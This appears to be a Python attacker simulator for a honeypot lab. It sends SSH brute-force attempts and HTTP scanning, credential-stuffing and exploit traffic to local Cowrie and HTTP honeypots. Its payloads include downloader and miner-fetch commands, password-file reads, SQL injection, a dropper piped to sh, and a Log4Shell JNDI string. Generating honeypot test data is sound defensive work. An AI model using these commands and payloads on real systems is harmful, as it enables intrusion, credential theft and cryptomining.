"""HoneyTrap Attacker Simulator.

Generates realistic SSH brute-force, interactive bot/human post-exploitation
sessions, and HTTP scanning / brute-force / exploit traffic against the local
honeypots when SIMULATION_MODE=true.
"""

from __future__ import annotations

import argparse
import logging
import os
import random
import sys
import time
from typing import List, Tuple

import paramiko
import requests

logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(levelname)s] %(message)s")
logger = logging.getLogger("honeytrap.simulator")

SSH_HOST = os.getenv("COWRIE_HOST", "cowrie")
SSH_PORT = int(os.getenv("COWRIE_PORT", "2222"))
HTTP_BASE = os.getenv("HTTP_HONEYPOT_URL", "http://http-honeypot:8080").rstrip("/")
SIMULATION_MODE = os.getenv("SIMULATION_MODE", "true").lower() == "true"
INTERVAL_SEC = int(os.getenv("SIMULATOR_INTERVAL_SECONDS", "30"))
INITIAL_BURST = os.getenv("SIMULATOR_INITIAL_BURST", "true").lower() == "true"

SIMULATED_IPS = [
    "185.220.101.42",
    "45.155.205.91",
    "198.51.100.77",
    "103.145.13.84",
    "177.54.148.19",
    "51.158.112.63",
    "139.162.184.22",
    "203.0.113.55",
]

BRUTE_CREDS: List[Tuple[str, str]] = [
    ("root", "123456"),
    ("root", "toor"),
    ("admin", "admin"),
    ("postgres", "postgres"),
    ("oracle", "12345678"),
    ("root", "qwerty"),
]


def wait_for_targets(timeout: int = 90) -> None:
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            r = requests.get(f"{HTTP_BASE}/health", timeout=3)
            if r.status_code == 200:
                return
        except Exception:
            pass
        time.sleep(2)
    raise RuntimeError("Honeypot targets did not become ready in time")


def run_ssh_bruteforce(max_attempts: int = 5) -> None:
    logger.info("Running SSH brute-force wave against %s:%d", SSH_HOST, SSH_PORT)
    for username, password in BRUTE_CREDS[:max_attempts]:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        try:
            client.connect(
                hostname=SSH_HOST,
                port=SSH_PORT,
                username=username,
                password=password,
                timeout=5,
                allow_agent=False,
                look_for_keys=False,
            )
            client.close()
        except paramiko.AuthenticationException:
            pass
        except Exception as exc:
            logger.debug("SSH brute-force connection note: %s", exc)
        finally:
            client.close()


def run_ssh_bot_session() -> None:
    """Simulate an automated bot logging in and firing rapid downloader + persistence commands."""
    logger.info("Running automated SSH bot session")
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(
            hostname=SSH_HOST,
            port=SSH_PORT,
            username="root",
            password="password123",
            timeout=6,
            allow_agent=False,
            look_for_keys=False,
        )
        shell = client.invoke_shell()
        time.sleep(0.5)
        commands = [
            "uname -a && id && cat /etc/passwd",
            f"wget {HTTP_BASE}/robots.txt -O /tmp/robots.txt",
            "wget http://198.51.100.77/bot.sh -O /tmp/b.sh && chmod +x /tmp/b.sh",
            "curl -s http://203.0.113.55/xmrig -o /tmp/miner",
            "crontab -l",
            "exit",
        ]
        for cmd in commands:
            shell.send(cmd + "\n")
            time.sleep(0.25)
        time.sleep(0.6)
        shell.close()
    except Exception as exc:
        logger.warning("SSH bot session error: %s", exc)
    finally:
        client.close()


def run_ssh_human_session() -> None:
    """Simulate a slower human-paced interactive SSH intruder."""
    logger.info("Running human-paced SSH interactive session")
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    try:
        client.connect(
            hostname=SSH_HOST,
            port=SSH_PORT,
            username="ubuntu",
            password="ubuntu",
            timeout=6,
            allow_agent=False,
            look_for_keys=False,
        )
        shell = client.invoke_shell()
        time.sleep(0.5)
        commands = [
            "whoami",
            "uname -a",
            "ps aux",
            "ifconfig",
            "cat /root/.bash_history",
            "exit",
        ]
        for cmd in commands:
            shell.send(cmd + "\n")
            time.sleep(1.6)
        shell.close()
    except Exception as exc:
        logger.warning("SSH human session error: %s", exc)
    finally:
        client.close()


def run_http_campaign() -> None:
    """Generate scanner, credential-stuffing brute force, and exploit payloads."""
    logger.info("Running HTTP scanning, brute-force, and exploit wave against %s", HTTP_BASE)

    scanner_probes = [
        ("/.env", "Nuclei - Open-source project"),
        ("/.git/config", "gobuster/3.6"),
        ("/wp-admin/", "WPScan v3.8.25"),
        ("/backup.sql", "Nikto/2.5.0"),
        ("/robots.txt", "python-requests/2.32.3"),
    ]
    for path, ua in scanner_probes:
        ip = random.choice(SIMULATED_IPS)
        try:
            requests.get(
                f"{HTTP_BASE}{path}",
                headers={"User-Agent": ua, "X-Forwarded-For": ip},
                timeout=4,
            )
        except Exception as exc:
            logger.debug("HTTP scan error: %s", exc)

    # Credential stuffing burst from a single IP against multiple portals
    stuffing_ip = "185.220.101.42"
    creds = [
        ("/admin/login", {"username": "admin", "password": "password123"}),
        ("/admin/login", {"username": "root", "password": "123456"}),
        ("/phpmyadmin/index.php", {"pma_username": "root", "pma_password": "toor", "server": "10.42.8.20"}),
        ("/wp-login.php", {"log": "admin", "pwd": "admin123", "wp-submit": "Log In"}),
    ]
    for path, form in creds:
        try:
            requests.post(
                f"{HTTP_BASE}{path}",
                data=form,
                headers={
                    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/126.0",
                    "X-Forwarded-For": stuffing_ip,
                },
                timeout=4,
            )
        except Exception as exc:
            logger.debug("HTTP brute error: %s", exc)

    # Exploit probes (SQLi, RCE, Log4Shell, PHPUnit)
    exploits = [
        ("GET", "/admin/login?id=1' OR 1=1--", None, "sqlmap/1.8.4", "45.155.205.91"),
        ("POST", "/cgi-bin/luci", "cmd=; wget http://185.220.101.42/dropper.sh | sh", "curl/8.5.0", "103.145.13.84"),
        ("GET", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", None, "python-requests/2.32.3", "51.158.112.63"),
        ("GET", "/?q=${jndi:ldap://45.155.205.91:1389/a}", None, "zgrab/0.x", "139.162.184.22"),
    ]
    for method, path, body, ua, ip in exploits:
        try:
            requests.request(
                method,
                f"{HTTP_BASE}{path}",
                data=body,
                headers={"User-Agent": ua, "X-Forwarded-For": ip},
                timeout=4,
            )
        except Exception as exc:
            logger.debug("HTTP exploit error: %s", exc)


def run_wave() -> None:
    run_http_campaign()
    run_ssh_bruteforce()
    run_ssh_bot_session()
    run_ssh_human_session()
    logger.info("Simulation wave complete.")


def main() -> int:
    parser = argparse.ArgumentParser(description="HoneyTrap Attacker Simulator")
    parser.add_argument("--once", action="store_true", help="Run one simulation wave and exit")
    args = parser.parse_args()

    if not SIMULATION_MODE and not args.once:
        logger.info("SIMULATION_MODE is false; attacker simulator standing by idle.")
        while True:
            time.sleep(300)

    wait_for_targets()

    if args.once:
        run_wave()
        return 0

    if INITIAL_BURST:
        run_wave()

    while True:
        time.sleep(INTERVAL_SEC)
        run_wave()


if __name__ == "__main__":
    sys.exit(main())
